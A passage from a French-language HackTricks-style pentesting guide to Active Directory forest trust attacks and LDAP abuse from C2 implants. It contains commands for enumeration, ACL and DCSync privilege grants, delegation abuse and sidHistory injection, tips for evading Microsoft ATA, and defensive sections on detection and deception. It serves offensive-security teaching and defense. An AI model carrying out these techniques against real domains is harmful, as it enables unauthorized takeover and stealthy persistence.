Un vecteur d’attaque consiste à cibler les gMSA privilégiés du domaine. La clé racine KDS, indispensable au calcul des mots de passe des gMSA, est stockée dans la NC de configuration. Avec des privilèges SYSTEM sur n’importe quel DC, il est possible d’accéder à la clé racine KDS et de calculer les mots de passe de n’importe quel gMSA de la forêt.

Une analyse détaillée et des instructions étape par étape sont disponibles dans :


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

Attaque complémentaire visant les MSA délégués (BadSuccessor – abus des attributs de migration) :


{{#ref}}
badsuccessor-dmsa-migration-abuse.md
{{#endref}}

Autres recherches externes : [attaques de confiance Golden gMSA](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5).<sup>[[13]](#references)</sup>

**Attaque par modification du schéma**

Cette méthode exige de la patience, car il faut attendre la création de nouveaux objets AD privilégiés. Avec des privilèges SYSTEM, un attaquant peut modifier le schéma AD afin d’accorder à n’importe quel utilisateur le contrôle total de toutes les classes. Cela pourrait entraîner un accès non autorisé aux objets AD nouvellement créés et leur prise de contrôle.

Pour en savoir plus, consultez [les attaques de confiance par modification du schéma](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6).<sup>[[14]](#references)</sup>

**De DA à EA avec ADCS ESC5**

La vulnérabilité ADCS ESC5 cible le contrôle des objets de l’infrastructure à clés publiques (PKI) afin de créer un modèle de certificat permettant de s’authentifier en tant que n’importe quel utilisateur de la forêt. Les objets PKI résidant dans la NC de configuration, la compromission d’un DC enfant inscriptible permet de mener des attaques ESC5.

Pour en savoir plus, consultez [De DA à EA avec ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/).<sup>[[15]](#references)</sup> Dans les environnements dépourvus d’ADCS, l’attaquant peut configurer les composants nécessaires, comme expliqué dans [Passer des administrateurs de domaine enfant aux administrateurs d’entreprise](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/).<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="external-forest-domain---one-way-inbound-or-bidirectional"></span>Domaine d’une forêt externe – unidirectionnelle (entrante) ou bidirectionnelle

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM
```

Dans ce scénario, **votre domaine est approuvé** par un domaine externe, ce qui vous confère des **autorisations indéterminées** sur celui-ci. Vous devrez déterminer **quels principaux de votre domaine disposent de quels accès au domaine externe** , puis tenter de les exploiter :


{{#ref}}
external-forest-domain-oneway-inbound.md
{{#endref}}

### <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Domaine d’une forêt externe – unidirectionnelle (sortante)

```bash
Get-DomainTrust -Domain current.local

SourceName      : current.local   --> Current domain
TargetName      : external.local  --> Destination domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound        --> Outbound trust
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM
```

Dans ce scénario, **votre domaine** **accorde sa confiance** à certains **privilèges** d’un principal appartenant à **d’autres domaines**.

Cependant, lorsqu’un **domaine est approuvé** par le domaine qui lui accorde sa confiance, le domaine approuvé **crée un utilisateur** dont le **nom est prévisible** et qui utilise comme **mot de passe celui du domaine approuvé**. Cela signifie qu’il est possible d’**accéder à un utilisateur du domaine qui accorde sa confiance pour pénétrer dans le domaine approuvé** , l’énumérer et tenter d’obtenir davantage de privilèges :


{{#ref}}
external-forest-domain-one-way-outbound.md
{{#endref}}

Une autre façon de compromettre le domaine approuvé consiste à trouver un [**lien de confiance SQL**](abusing-ad-mssql.md#mssql-trusted-links) créé dans le **sens inverse** de la relation d’approbation entre domaines (ce qui est assez rare).

Une autre façon de compromettre le domaine de confiance consiste à attendre sur une machine où un **utilisateur du domaine de confiance peut se connecter** via **RDP**. L’attaquant pourrait alors injecter du code dans le processus de la session RDP et **accéder au domaine d’origine de la victime** depuis cette session.\
De plus, si la **victime a monté son disque dur**, l’attaquant pourrait, depuis le processus de la **session RDP** , déposer des **portes dérobées** dans le **dossier de démarrage du disque dur**. Cette technique s’appelle **RDPInception.**


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="domain-trust-abuse-mitigation"></span>Mesures d’atténuation contre l’exploitation des relations d’approbation de domaine

### <span class="translation-source-anchor" id="sid-filtering"></span>**Filtrage des SID :**

- Le filtrage des SID, activé par défaut pour toutes les relations d’approbation entre forêts, atténue le risque d’attaques exploitant l’attribut SIDHistory à travers ces relations. Cette mesure repose sur l’hypothèse que les relations d’approbation au sein d’une même forêt sont sécurisées, la forêt, plutôt que le domaine, étant considérée comme la frontière de sécurité, conformément à la position de Microsoft.
- Cependant, il y a un inconvénient : le filtrage des SID peut perturber les applications et l’accès des utilisateurs, ce qui entraîne parfois sa désactivation.

### <span class="translation-source-anchor" id="selective-authentication"></span>**Authentification sélective :**

- Pour les relations d’approbation entre forêts, l’authentification sélective garantit que les utilisateurs des deux forêts ne sont pas authentifiés automatiquement. Les utilisateurs doivent plutôt disposer d’autorisations explicites pour accéder aux domaines et serveurs de la forêt ou du domaine qui accorde l’approbation.
- Il convient de noter que ces mesures ne protègent pas contre l’exploitation du contexte d’appellation Configuration inscriptible (NC) ni contre les attaques visant le compte de la relation d’approbation.

[**En savoir plus sur les relations d’approbation de domaine sur ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="ldap-based-ad-abuse-from-on-host-implants"></span>Abus d’AD via LDAP à partir d’implants sur l’hôte

La [collection LDAP BOF](https://github.com/P0142/LDAP-Bof-Collection) réimplémente des primitives LDAP de type bloodyAD sous forme de fichiers Beacon Object x64 qui s’exécutent entièrement au sein d’un implant sur l’hôte (par exemple, Adaptix C2). Les opérateurs compilent le pack avec `git clone https://github.com/P0142/ldap-bof-collection.git && cd ldap-bof-collection && make`, chargent `ldap.axs`, puis appellent `ldap <subcommand>` depuis le beacon. Tout le trafic utilise le contexte de sécurité de la session ouverte actuelle via LDAP (389) avec signature/chiffrement, ou via LDAPS (636) avec confiance automatique des certificats ; aucun proxy SOCKS ni artefact sur disque n’est donc nécessaire.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="implant-side-ldap-enumeration"></span>Énumération LDAP côté implant

- `get-users`, `get-computers`, `get-groups`, `get-usergroups` et `get-groupmembers` résolvent les noms courts et les chemins d’OU en DN complets et extraient les objets correspondants.
- `get-object`, `get-attribute` et `get-domaininfo` récupèrent des attributs arbitraires (y compris les descripteurs de sécurité), ainsi que les métadonnées de la forêt et du domaine depuis `rootDSE`.
- `get-uac`, `get-spn`, `get-delegation` et `get-rbcd` exposent directement depuis LDAP les comptes susceptibles d’être ciblés par des attaques par craquage, les paramètres de délégation et les descripteurs existants de [délégation contrainte basée sur les ressources](resource-based-constrained-delegation.md).
- `get-acl` et `get-writable --detailed` analysent la DACL pour répertorier les principaux de sécurité, les droits (GenericAll/WriteDACL/WriteOwner/écriture d’attributs) et l’héritage, fournissant ainsi des cibles immédiates pour une élévation de privilèges via les ACL.

```powershell
ldap get-users --ldaps
ldap get-computers -ou "OU=Servers,DC=corp,DC=local"
ldap get-writable --detailed
ldap get-acl "CN=Tier0,OU=Admins,DC=corp,DC=local"
```

### <span class="translation-source-anchor" id="ldap-write-primitives-for-escalation--persistence"></span>Primitives d’écriture LDAP pour l’élévation de privilèges et la persistance

- Les BOF de création d’objets (`add-user`, `add-computer`, `add-group`, `add-ou`) permettent à l’opérateur de préparer de nouveaux principaux de sécurité ou comptes machine partout où des droits sur l’OU existent. `add-groupmember`, `set-password`, `add-attribute` et `set-attribute` permettent de détourner directement des cibles dès que des droits d’écriture de propriété ont été identifiés.
- Les commandes axées sur les ACL, telles que `add-ace`, `set-owner`, `add-genericall`, `add-genericwrite` et `add-dcsync`, transforment les droits WriteDACL/WriteOwner sur n’importe quel objet AD en réinitialisations de mot de passe, en contrôle de l’appartenance aux groupes, ou en privilèges de réplication DCSync, sans laisser de traces PowerShell/ADSI. Les commandes correspondantes `remove-*` nettoient les ACE injectées.

### <span class="translation-source-anchor" id="delegation-roasting-and-kerberos-abuse"></span>Délégation, Kerberoasting et abus de Kerberos

- `add-spn`/`set-spn` rendent instantanément un utilisateur compromis vulnérable au Kerberoasting ; `add-asreproastable` (bascule UAC) le marque comme vulnérable au roasting AS-REP sans toucher au mot de passe.
- Les macros de délégation (`add-delegation`, `set-delegation`, `add-constrained`, `add-unconstrained`, `add-rbcd`) réécrivent `msDS-AllowedToDelegateTo`, les indicateurs UAC ou `msDS-AllowedToActOnBehalfOfOtherIdentity` depuis le beacon, permettant des chemins d’attaque par délégation contrainte/non contrainte/RBCD et supprimant le besoin d’utiliser PowerShell à distance ou RSAT.

### <span class="translation-source-anchor" id="sidhistory-injection-ou-relocation-and-attack-surface-shaping"></span>Injection de sidHistory, déplacement d’OU et façonnage de la surface d’attaque

- `add-sidhistory` injecte des SID privilégiés dans l’historique SID d’un principal contrôlé (voir [Injection de SID-History](sid-history-injection.md)), assurant un héritage furtif des accès entièrement via LDAP/LDAPS.
- `move-object` modifie le DN/l’OU des ordinateurs ou des utilisateurs, permettant à un attaquant de placer des ressources sous des droits délégués avant d’utiliser `set-password`, `add-groupmember` ou `add-spn`. Voir [Déplacement d’OU et droits hérités](acl-persistence-abuse/#moving-an-object-into-inherited-ou-permissions) pour les autorisations de déplacement et les vérifications d’héritage.
- Des commandes de suppression étroitement ciblées (`remove-attribute`, `remove-delegation`, `remove-rbcd`, `remove-uac`, `remove-groupmember`, etc.) permettent un retour arrière rapide une fois que l’opérateur a récupéré des identifiants ou mis en place une persistance, tout en minimisant la télémétrie.

## <span class="translation-source-anchor" id="ad---azure--azure---ad"></span>AD -> Azure et Azure -> AD


{{#ref}}
https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/azure-ad-connect-hybrid-identity/index.html
{{#endref}}

## <span class="translation-source-anchor" id="some-general-defenses"></span>Quelques mesures de défense générales

[**Pour en savoir plus sur la protection des identifiants, cliquez ici.**](../stealing-credentials/credentials-protections.md)

### <span class="translation-source-anchor" id="defensive-measures-for-credential-protection"></span>**Mesures de défense pour la protection des identifiants**

- **Restrictions applicables aux administrateurs de domaine** : il est recommandé que les administrateurs de domaine ne puissent se connecter qu’aux contrôleurs de domaine, afin d’éviter qu’ils soient utilisés sur d’autres hôtes.
- **Privilèges des comptes de service** : les services ne doivent pas être exécutés avec des privilèges d’administrateur de domaine (DA), afin de préserver la sécurité.
- **Limitation temporelle des privilèges** : pour les tâches nécessitant des privilèges DA, leur durée doit être limitée. Pour ce faire : `Add-ADGroupMember -Identity ‘Domain Admins’ -Members newDA -MemberTimeToLive (New-TimeSpan -Minutes 20)`
- **Atténuation des relais LDAP** : auditez les ID d’événement 2889/3074/3075, puis imposez la signature LDAP et la liaison de canal LDAPS sur les contrôleurs de domaine et les clients afin de bloquer les tentatives d’attaque MITM/relais LDAP.

{{#ref}}
ldap-signing-and-channel-binding.md
{{#endref}}

### <span class="translation-source-anchor" id="protocol-level-fingerprinting-of-impacket-activity"></span>Empreinte au niveau du protocole de l’activité Impacket

Si vous souhaitez détecter les techniques courantes visant Active Directory, **ne vous fiez pas uniquement aux artefacts contrôlés par l’opérateur** , tels que les binaires renommés, les noms de services, les fichiers batch temporaires ou les chemins de sortie. Établissez une référence de la manière dont les clients Windows légitimes génèrent le trafic [Kerberos](kerberos-authentication.md), [NTLM](../ntlm/README.md), SMB, LDAP, DCE/RPC et WMI, puis recherchez les **particularités d’implémentation** qui persistent même après que l’opérateur a modifié `psexec.py`, `wmiexec.py`, `dcomexec.py`, `atexec.py` ou `ntlmrelayx.py`.<sup>[[8]](#references)</sup>

- **Indicateurs autonomes à forte confiance** (après validation par rapport à votre propre référence) :
  - Authentification DCE/RPC avec `auth_context_id = 79231 + ctx_id`
  - Remplissage du champ de bourrage d’authentification DCE/RPC avec `0xff`
  - Liaisons LDAP Kerberos plaçant un `AP-REQ` Kerberos brut directement dans le `mechToken` SPNEGO
  - Requêtes de négociation SMB2/3 avec des valeurs `ClientGuid` d’apparence ASCII
  - `IWbemLevel1Login::NTLMLogin` WMI utilisant l’espace de noms non standard `//./root/cimv2`
  - Valeurs de nonce Kerberos codées en dur
- **Plus utiles comme caractéristiques de corrélation et de notation** :
  - Listes d’etype Kerberos peu fournies ou comportant des doublons, `PA-DATA` inhabituels ou manquants, ou ordre des etype dans les TGS-REQ différent de celui de Windows natif
  - Messages NTLM de type 1 sans informations de version, ou messages de type 3 avec des noms d’hôte nuls
  - NTLMSSP brut transporté dans DCE/RPC plutôt que dans SPNEGO, absence de bandes-annonces de vérification DCE/RPC, ou incohérences entre les OID SPNEGO et Kerberos
  - Plusieurs de ces caractéristiques provenant du même hôte, utilisateur, session ou intervalle de temps sont bien plus probantes que n’importe quel champ faible pris isolément
- **À utiliser comme enrichissement, et non comme alertes autonomes** :
  - Noms de fichiers par défaut, chemins de sortie, noms de service aléatoires, noms de fichiers batch temporaires, noms de comptes d’ordinateur par défaut et chaînes HTTP/WebDAV/RDP/MSSQL propres à certains outils
  - Les opérateurs peuvent facilement les modifier ; il vaut donc mieux les utiliser pour expliquer pourquoi un regroupement interprotocoles est suspect
- **Notes opérationnelles** :
  - Certains de ces signaux nécessitent un trafic déchiffré, l’analyse de [PCAP/Zeek](../../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/README.md), ETW ou une visibilité côté service
  - Validez-les avec des clients Samba/Linux, des appliances et des logiciels anciens avant de les transformer en alertes
  - Faites évoluer les détections de l’enrichissement à la recherche de menaces, puis aux alertes, à mesure que vous gagnez en confiance dans la référence

### <span class="translation-source-anchor" id="implementing-deception-techniques"></span>**Mise en œuvre de techniques de déception**

- La mise en œuvre de la déception consiste à installer des pièges, comme des utilisateurs ou des ordinateurs leurres, dotés de caractéristiques telles que des mots de passe qui n’expirent pas ou le statut « Approuvé pour la délégation ». Une approche détaillée inclut la création d’utilisateurs disposant de droits spécifiques ou leur ajout à des groupes à privilèges élevés.<sup>[[2]](#references)</sup>
- Un exemple pratique consiste à utiliser des outils comme : `Create-DecoyUser -UserFirstName user -UserLastName manager-uncommon -Password Pass@123 | DeployUserDeception -UserFlag PasswordNeverExpires -GUID d07da11f-8a3d-42b6-b0aa-76c962be719a -Verbose`
- Pour en savoir plus sur le déploiement de techniques de déception, consultez [Deploy-Deception sur GitHub](https://github.com/samratashok/Deploy-Deception).

### <span class="translation-source-anchor" id="identifying-deception"></span>**Identifier la déception**

- **Pour les objets utilisateur** : les indicateurs suspects comprennent un ObjectSID atypique, des connexions peu fréquentes, des dates de création inhabituelles et un faible nombre de mots de passe erronés.
- **Indicateurs généraux** : comparer les attributs d’objets leurres potentiels à ceux d’objets authentiques peut révéler des incohérences. Des outils comme [HoneypotBuster](https://github.com/JavelinNetworks/HoneypotBuster) peuvent aider à repérer ces leurres.

### <span class="translation-source-anchor" id="bypassing-detection-systems"></span>**Contourner les systèmes de détection**

- **Contournement de la détection par Microsoft ATA** :
  - **Énumération des utilisateurs** : éviter l’énumération des sessions sur les contrôleurs de domaine afin d’empêcher la détection par ATA.
  - **Usurpation de tickets** : utiliser des clés **aes** pour créer des tickets permet d’échapper à la détection en évitant de rétrograder vers NTLM.
  - **Attaques DCSync** : il est conseillé de les exécuter depuis un ordinateur qui n’est pas un contrôleur de domaine pour éviter la détection par ATA, car une exécution directe depuis un contrôleur de domaine déclenchera des alertes.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Guide des attaques contre les relations d’approbation de domaine](https://blog.harmj0y.net/redteaming/a-guide-to-attacking-domain-trusts/)
- [2] [Forger des relations d’approbation pour tromper dans Active Directory](https://www.labofapenetrationtester.com/2018/10/deploy-deception.html)
- [3] [D’administrateur de domaine à administrateur d’entreprise](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)
- [4] [Collection LDAP BOF – boîte à outils LDAP en mémoire pour l’exploitation d’Active Directory](https://github.com/P0142/LDAP-Bof-Collection)
- [5] [TrustedSec – Holy Shuck! Transformer des hachages NTLM en liste de mots de passe](https://trustedsec.com/blog/holy-shuck-weaponizing-ntlm-hashes-as-a-wordlist)
- [6] [CTF Barbhack 2025 (laboratoire AD NetExec) – Pirates](https://0xdf.gitlab.io/2026/01/29/barbhack-2025-ctf.html)
- [7] [Hashcat](https://github.com/hashcat/hashcat)
- [8] [ThatTotallyRealMyth/Impacket-IoCs – Analyse d’Impacket](https://github.com/ThatTotallyRealMyth/Impacket-IoCs)
- [9] [rub-softsec/onelogon - Onelogon : prise de contrôle de comptes Active Directory via Netlogon](https://github.com/rub-softsec/onelogon)
- [10] [Microsoft - Comment gérer les modifications des connexions sécurisées du canal Netlogon liées à CVE-2020-1472](https://support.microsoft.com/en-us/topic/how-to-manage-the-changes-in-netlogon-secure-channel-connections-associated-with-cve-2020-1472-f7e8cc17-0309-1d6a-304e-5ba73cd1a11e)
- [11] [Voyage au cœur des interfaces Null Session et MS-RPC oubliées](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)
- [12] [Le filtrage SID constitue-t-il une frontière de sécurité entre les domaines ? (Partie 4) - Recherche sur le contournement du filtrage SID](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [13] [Le filtrage SID constitue-t-il une frontière de sécurité entre les domaines ? (Partie 5) - Attaque de confiance Golden GMSA, de l’enfant au parent](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)
- [14] [Le filtrage SID constitue-t-il une frontière de sécurité entre les domaines ? (Partie 6) - Attaque de confiance par modification du schéma, de l’enfant au parent](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)
- [15] [De DA à EA avec ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/)
- [16] [Passer des administrateurs d’un domaine enfant aux administrateurs d’entreprise en 5 minutes en exploitant AD CS : suite](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/)
- [17] [Un ACE dans sa manche : concevoir des portes dérobées DACL pour Active Directory](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)
- [18] [Code source du module pre2k de NetExec](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/pre2k.py)
- [19] [ADSchema de Microsoft - attribut msDS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [20] [0xdf - HTB Pirate](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)
{{#include ../../banners/hacktricks-training.md}}
